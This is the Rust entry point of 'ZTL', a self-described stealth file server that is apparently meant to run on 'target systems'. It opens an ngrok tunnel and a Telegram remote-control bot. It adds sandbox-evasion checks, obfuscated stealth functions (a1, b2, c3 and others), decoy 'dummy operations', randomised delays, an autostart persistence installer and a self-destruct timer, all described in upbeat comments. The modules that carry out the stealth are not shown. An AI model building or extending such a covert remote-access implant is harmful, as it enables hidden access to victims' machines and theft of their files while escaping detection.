//! # ZTL (Zero Time Link) - The Heart of the Operation
//! 
//! Welcome to ZTL, where secure file transfers meet stealth technology. This is where everything
//! comes together - think of this as the conductor of our digital orchestra.
//! 
//! ## What Makes ZTL Special?
//! 
//! ZTL isn't just another file server. It's a sophisticated piece of software designed for situations
//! where you need to move files quickly, securely, and without leaving traces. Whether you're a
//! security researcher, pentester, or just someone who values privacy, ZTL has your back.
//! 
//! ## The Magic Under the Hood
//! 
//! * **Smart Web Server**: Built on Actix-web, it's fast and handles multiple users like a pro
//! * **Automatic Tunneling**: Uses ngrok to punch through firewalls and NAT - no port forwarding hassles
//! * **Stealth Mode**: Flies under the radar with advanced evasion techniques
//! * **Self-Destruct**: Like something out of a spy movie - automatically cleans up after itself
//! * **Dynamic Everything**: Ports, delays, behaviors - nothing is predictable
//! * **Telegram Integration**: Get updates on your phone, control remotely
//! 
//! ## How It All Works Together
//! 
//! Think of ZTL as a Swiss Army knife for file operations:
//! 1. **Authentication**: Keeps the bad guys out with solid login protection
//! 2. **File Server**: Handles your uploads/downloads with a beautiful web interface
//! 3. **Tunneling**: Makes your local server accessible from anywhere on the internet
//! 4. **Stealth Operations**: Keeps everything running smoothly without attracting attention
//! 5. **Monitoring**: Watches network connectivity and heals itself if things go wrong
//! 
//! ## Security Philosophy
//! 
//! We believe in defense in depth. Every layer matters:
//! * Session cookies for authentication (no tokens floating around)
//! * Encrypted everything (files, configs, communications)
//! * Stealth operations that adapt to their environment
//! * Time-based self-destruction (because permanent is rarely good in security)
//! * Dynamic resource management (behaves like normal software)

mod auth;
mod config;
mod connectivity;
mod encryption;
mod file_server;
mod ngrok;
mod notification;
mod stealth;
mod utils;
mod autostart;
mod telegram_bot;

use actix_web::{
    App, HttpServer, middleware,
    web::{self, Form},
    HttpResponse, cookie::Cookie,
};
use log::{info, error};
use rand::Rng;
use std::sync::Arc;
use tokio::sync::Mutex;
use tokio::time::{sleep, Duration};
use serde::Deserialize;
use askama::Template;
use crate::auth::{AuthState, LoginTemplate};
use crate::config::Config;
use crate::file_server::FileServer;
use crate::ngrok::setup_ngrok_tunnel;
use crate::stealth::{a1, b2, c3, d4, u21, v22, perform_dummy_operations};
use crate::utils::find_available_port;
use std::sync::atomic::{AtomicBool, Ordering};

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

/// Simple login form structure
/// 
/// Nothing fancy here - just captures what users type into the login form.
/// We keep it simple because sometimes simple is more secure.
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Shows the login page to users
/// 
/// This is the front door to ZTL. We render a clean, simple login form that doesn't
/// scream "I'm a security tool!" - it just looks like any other login page you'd find
/// on the internet.
async fn login_page() -> HttpResponse {
    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

/// Handles login attempts
/// 
/// When someone submits the login form, this is where the magic happens. We check their
/// credentials against our user database and either let them in or politely tell them
/// to try again. On success, we set a secure session cookie and redirect them to the
/// main file interface.
/// 
/// Security note: We use secure, HTTP-only cookies to prevent XSS attacks.
async fn login_handler(
    form: Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    if auth_state.validate_user(&form.username, &form.password).await {
        HttpResponse::Found()
            .cookie(
                Cookie::build("ztl_session", "authenticated")
                    .path("/")
                    .secure(true)
                    .http_only(true)
                    .finish(),
            )
            .append_header(("Location", "/"))
            .finish()
    } else {
        let template = LoginTemplate {
            error: Some("Invalid username or password".to_string()),
        };
        match template.render() {
            Ok(body) => HttpResponse::Ok()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::InternalServerError().finish(),
        }
    }
}

/// The self-destruct mechanism
/// 
/// This is our insurance policy. ZTL automatically shuts down after a set time to ensure
/// it doesn't run indefinitely on target systems. Think of it as a dead man's switch -
/// if something goes wrong or we forget about it, ZTL cleans up after itself.
/// 
/// By default, it gives you 1 hour to do your work, then gracefully exits.
async fn start_self_destruct_timer(duration: Duration) {
    info!("Self-destruct timer started for {} seconds", duration.as_secs());
    sleep(duration).await;
    info!("Self-destruct timer expired, initiating shutdown...");
    SHUTDOWN_SIGNAL.store(true, Ordering::SeqCst);
}

/// The main event - where ZTL comes to life
/// 
/// This is where we orchestrate the entire operation. We start by doing some sneaky
/// environment checks (gotta make sure we're not in a sandbox), then spin up all our
/// services: the web server, tunneling, stealth operations, and monitoring.
/// 
/// It's like conducting a symphony - every component has to start at the right time
/// and work together harmoniously.
#[actix_web::main]
async fn main() -> std::io::Result<()> {
    // Initialize logger
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));
    // Handle CLI flags early
    {
        let args: Vec<String> = std::env::args().collect();
        if args.iter().any(|a| a == "--install-autostart") {
            match autostart::install_autostart() {
                Ok(msg) => {
                    info!("{}", msg);
                    println!("{}", msg);
                    // Exit after installing autostart; do NOT start the app
                    std::process::exit(0);
                }
                Err(e) => {
                    error!("Autostart install failed: {}", e);
                    eprintln!("Autostart install failed: {}", e);
                    // Exit with failure; do NOT start the app
                    std::process::exit(1);
                }
            }
        } else if args.iter().any(|a| a == "--uninstall-autostart") {
            match autostart::uninstall_autostart() {
                Ok(msg) => {
                    info!("{}", msg);
                    println!("{}", msg);
                    std::process::exit(0);
                }
                Err(e) => {
                    error!("Autostart uninstall failed: {}", e);
                    eprintln!("Autostart uninstall failed: {}", e);
                    std::process::exit(1);
                }
            }
        }
    }
    
    // Initialize random seed
    let sleep_time = {
        let mut rng = rand::thread_rng();
        rng.gen_range(5000..10000)
    };
    sleep(Duration::from_millis(sleep_time)).await;

    // Stealth checks
    if a1() {
        error!("Env check failed, exiting...");
        std::process::exit(1);
    }
    
    // Start dummy operations in background
    std::thread::spawn(move || {
        tokio::runtime::Runtime::new()
            .unwrap()
            .block_on(async {
                perform_dummy_operations().await;
            });
    });
    
    // Execute stealth functions
    b2().await;
    u21().await;
    c3().await;
    d4().await;
    v22().await;
    
    // Create config and auth state
    let mut config = Config::new();
    let auth_state = web::Data::new(AuthState::new());
    
    // Find an available port dynamically, starting with the configured port
    let preferred_port = config.port;
    let actual_port = find_available_port(preferred_port, None)
        .expect("Failed to find an available port");
    config.port = actual_port;
    
    let config = Arc::new(config);
    let file_server = Arc::new(Mutex::new(FileServer::new()));
    
    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    info!("Service on {}", server_address);
    
    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();

    // Start self-destruct timer (1 hour)
    tokio::spawn(start_self_destruct_timer(Duration::from_secs(3600)));
    
    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new().add(("X-Frame-Options", "DENY")))
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(file_server::index)
            .service(file_server::download_folder)
            .service(file_server::preview)
            .service(file_server::upload_files)
            .service(file_server::download_file)
    })
    .bind(&server_address)?
    .run();
    
    // Setup ngrok and connectivity monitor in the background
    let config_clone = config.clone();
    tokio::spawn(async move {
        let sleep_time = {
            let mut rng = rand::thread_rng();
            rng.gen_range(500..1500)
        };
        sleep(Duration::from_millis(sleep_time)).await;
        
        // Initial ngrok setup
        let public_url = setup_ngrok_tunnel(config_clone.port).await;
        if !public_url.is_empty() {
            info!("Accessible at {}", public_url);
            
            // Start connectivity monitoring
            let mut monitor = connectivity::ConnectivityMonitor::new(config_clone.port);
            monitor.start_monitoring().await;
        } else {
            error!("Initial tunnel setup failed");
        }
    });

    // Start Telegram bot in the background
    tokio::spawn(async {
        if let Err(e) = telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    });

    // Monitor for shutdown signal
    let server_handle = server.handle();
    tokio::spawn(async move {
        while !SHUTDOWN_SIGNAL.load(Ordering::SeqCst) {
            sleep(Duration::from_secs(1)).await;
        }
        info!("Shutdown signal received, stopping server...");
        server_handle.stop(true).await;
    });
    
    // Wait for server to complete
    server.await
}